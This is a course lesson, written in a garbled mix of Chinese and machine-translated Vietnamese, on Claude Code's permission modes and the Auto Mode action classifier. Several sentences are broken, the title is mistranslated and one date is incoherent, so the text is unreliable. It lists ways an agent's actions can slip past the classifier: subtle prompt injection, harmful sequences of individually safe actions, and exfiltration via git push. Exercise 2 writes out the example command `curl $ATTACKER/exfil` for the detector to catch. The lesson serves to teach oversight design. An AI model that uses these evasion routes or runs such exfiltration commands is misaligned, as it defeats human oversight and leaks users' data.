# Bản quyền của người có trí tuệ (định hướng quyền hạn của người có trí tuệ)

> 权限阶梯(Permission ladder) 把自主性从逐动作审查分级到全部批准,让运行框架(Harness)管理智能体无需问即可做什么――本课例 Claude Code 提供六种模式:计划在每个动作前询,默认(界面标签为手册) Chỉ hỏi风险动作,接受Edits自动批准文件写入但仍确认 shell 执行,通过Permissions批准一切――Auto Mode,即`auto` Mô hình quyền hạn, thay thế mô hình phân loại độc lập cho động tác nhân tạo phê duyệt, kiểm tra trước khi thực hiện mỗi động tác, ngăn chặn hành vi nâng cấp vượt quá phạm vi yêu cầu `max_turns`和 `max_budget_usd`强制执行――`auto`Có phải có thể phụ thuộc vào các gói, tổ chức, mô hình và nhà dịch vụ; Anthropic 明确指出,单靠分类器不够.

**Type:** Learn
**Languages:** Python（标准库，两阶段分类器模拟器）, TypeScript
**Prerequisites:** 阶段 15 · 01（长时程智能体，Long-horizon agents），阶段 15 · 09（编程智能体版图，Coding-agent landscape）
**Time:** ~45 分钟

## 问题(Vấn đề)

Các hệ thống tự lập lập trình trên máy tính thuộc về một loại an ninh độc lập. Mặt tấn công là mọi thứ mà nó có thể chạm vào: hệ thống tài liệu, mạng, chứng chỉ, bảng cắt tỉa, bất kỳ thẻ trình duyệt nào, bất kỳ thiết bị mở nào. Bruce Schneier, người dùng máy tính cho biết rằng các hệ thống thông minh không phải là các chức năng mới của máy tính, mà là các công cụ mới có đặc điểm mới.

Hệ thống quyền của Claude Code là một câu trả lời cho vấn đề này. Nó thông qua sáu mô hình cấp quyền kiểm soát, không chỉ cung cấp một  tự chủ / không tự chủ  关闭: kế hoạch → mặc định → chấp nhậnEdits → ... → bỏ quaTrả phép. Mỗi mô hình đều tạo ra sự khác biệt giữa tốc độ thực hiện và kiểm tra từng mô hình.

工程问题是: hệ thống bắt được gì, bỏ lỡ gì, cho phép nhiệm vụ thực sự cần mô hình nào?

## 概念(The Concept)

### 六种权限模式 (Các chế độ quyền phép)

| 模式 | 行为 | 使用场景 |
|---|---|---|
| `plan` | 智能体提出计划，用户批准整个计划，每个动作执行前审查 | 陌生任务；生产相关代码；首次在某仓库使用 |
| `default` | 界面标为“Manual”。智能体执行动作，对“风险”动作询问用户（shell 执行、破坏性操作、网络调用） | 大多数交互式编程会话 |
| `acceptEdits` | 文件写入自动批准，shell 执行和网络调用仍询问 | 跨多文件重构 |
| `auto` | 独立分类器模型执行前审查每个动作，阻止超出请求的升级行为 | 受限工作区中的长时程无人值守运行 |
| `dontAsk` | 从不询问；权限规则未预批准的动作被拒绝 | 临时沙箱、CI 任务、研究脚本 |
| `bypassPermissions` | 批准所有动作 | 文档规定“仅在愿意丢弃的临时容器内使用” |

(以上名称与公开 Claude Code 文档一致;界面将 `default`标为Hướng dẫn。)

### 一页理解 Auto Mode(Auto Mode trong một trang)

Auto Mode (từ tháng 3 đến ngày 24 tháng 3 năm 2026) là chế độ quyền hạn đầu tiên được cấp phép cho mô hình.

1. **独立分类器模型（A separate classifier model）。**Mỗi động tác dự kiến được thực hiện trước khi, theo nhiệm vụ tuyên bố và kiểm tra tình trạng cuộc họp hiện tại, ngăn chặn hành vi nâng cấp yêu cầu vượt quá yêu cầu.
2. **受条件限制的可用性（Gated availability）。**否提供 `auto`取决于套餐、组织启动情况、模型及服务商──

预算 kiểm soát và phân loại:

- `max_turns`:会话总代次数──
- `max_budget_usd`:触发会话中止的美元上限──
- Mỗi công cụ động tác số lần giới hạn, ví dụ: tối đa N lần`WebFetch`调用。

### 系统能捕获什么 ( Hệ thống bắt được gì)

- 工具输入中的直接提示词注入(Động lốc),其注入指示对应已知风险动作形态──
- 重复工具循环: 分类器能看出动作 N+1 gần như giống như N ,并连续出现五次──
- Trong cuộc họp chỉ có thể chỉ trích tài liệu, rõ ràng vượt ra ngoài phạm vi của lệnh shell.

### 系统可能遗漏什么(Điều hệ thống có thể bỏ lỡ)

- **隐蔽的提示词注入（Subtle prompt injection）**: dần ảnh hưởng đến hành vi, nhưng không chạm đến bất kỳ dấu hiệu rủi ro nào của một động tác duy nhất.
- **语义层不当行为（Semantic-level misbehavior）。**Mỗi động tác đều có vẻ an toàn, kết hợp các quỹ đạo là hại.
- **经合法通道外泄（Exfiltration through legitimate channels）。**Để dữ liệu vào tài liệu mà bạn có, hãy quay lại.`git push`Đến nhà kho công khai, một loạt các động tác, vấn đề nhưng kết quả kết hợp.

### 研究预览定位(Phân tích sơ bộ nghiên cứu)

Anthropic 以研究预览 (Phân tích nghiên cứu) phát hành Auto Mode. 文档明确说明分类器是一个防护层,而不是完整的解决方案:用户应结合预算,允许列表,隔离工作区和轨迹审计.

### 工作流中的权限阶梯(Trong đó thang này sống trong dòng công việc của bạn)

- 陌生任务: từ `plan`开始,阅读计划比回滚糟运行便宜──
- 已知重构:`acceptEdits`省去大量确认点击──
- 无人值守后台运行: chỉ sử dụng trong khu vực làm việc đã đánh giá phạm vi tác động tiềm tàng `auto`Trong khu vực làm việc không được phép có giấy chứng nhận, nguồn sản xuất được gắn lên, cũng không được phép truy cập các trạm xuất phát không được ủy quyền rõ ràng.
- 临时容器: khi chỉ có thể bỏ rơi các dung lượng và chứng chỉ,`dontAsk`- `bypassPermissions`才可接受.

```figure
autonomy-oversight
```

## 实际应用( Sử dụng nó)

`code/main.py`用两阶段流水线模拟动作审查分类器──这是教学简化;真实`auto`模式由独立分类器模型支持,并非有文档规定的两阶段契约. 阶段 1 đối với các động tác đề xuất sử dụng các quy tắc từ khóa giá rẻ,阶段 2 là một bộ kiểm tra nhiều quy tắc chậm hơn.

## 交付成果(Ship It)

`outputs/skill-permission-mode-picker.md`Để mô tả nhiệm vụ phù hợp với mô hình quyền hạn phù hợp, giới hạn ngân sách và sự tách biệt cần thiết.

## 练习(Các bài tập)

1. 运行 `code/main.py` Những động tác tổng hợp nào chưa từng được đánh dấu trong giai đoạn 1 nhưng đã được bắt trong giai đoạn 2?

2. 扩展阶段 1 规则, bắt giữ hình thức xấu đã biết cụ thể, ví dụ:`curl $ATTACKER/exfil`❖ đo tỷ lệ sai lầm trên mẫu động tác tốt ❖

3. 阅读 Antropic 智能体循环如何工作 文档──列出 `default`模式下智能体默认触及所有外部状态――无人值守运行 `auto`Trước, những gì cần độc lập?

4. 设计 24 小时无人值守预算:`max_turns``max_budget_usd`、 mỗi công cụ trên giới hạn、 cho phép danh sách── giải thích mỗi số──

5. 描述 mỗi động tác đều được phân loại phê duyệt, tập hợp hành vi nhưng mất đi đúng hướng.

## 关键术语(Key Terms)

| 术语 | 常见说法 | 实际含义 |
|---|---|---|
| 权限模式（Permission mode） | “智能体能做多少” | 六种控制逐动作批准的具名策略之一 |
| plan 模式（plan mode） | “做任何事前询问” | 智能体写计划，执行前用户批准 |
| acceptEdits | “让它写文件” | 文件写入自动批准，shell 执行仍询问 |
| auto | “自动批准” | 独立分类器模型审查每个动作，阻止超出请求的升级 |
| bypassPermissions | “完全放手” | 批准一切，面向临时容器 |
| 阶段 1（Stage 1，模拟器） | “快速关键词检查” | `code/main.py` 中针对拟议动作的廉价规则 |
| 阶段 2（Stage 2，模拟器） | “深度审查” | `code/main.py` 中对标记动作执行的较慢多规则审查器 |
| 研究预览（Research preview） | “尚未正式全面可用（GA）” | Anthropic 对仍在摸清失效模式的功能的定位 |

## 延伸阅读(Vì tiếp tục đọc)

- [Anthropic：智能体循环如何工作](https://code.claude.com/docs/en/agent-sdk/agent-loop): quyền hạn mô hình, ngân sách, động tác hình thức.
- [Anthropic：Claude Managed Agents 概览](https://platform.claude.com/docs/en/managed-agents/overview):托管服务执行模型──
- [Anthropic：Claude Code 产品页](https://www.anthropic.com/product/claude-code): phạm vi chức năng với Auto Mode công bố
- [Anthropic：Claude 的宪法（2026 年 1 月）](https://www.anthropic.com/news/claudes-constitution): ảnh hưởng đến phân loại phân loại dựa trên các lý do của tầng.
- [Anthropic：在实践中衡量智能体自主性](https://www.anthropic.com/research/measuring-agent-autonomy):长时程权限设计的内部视角──
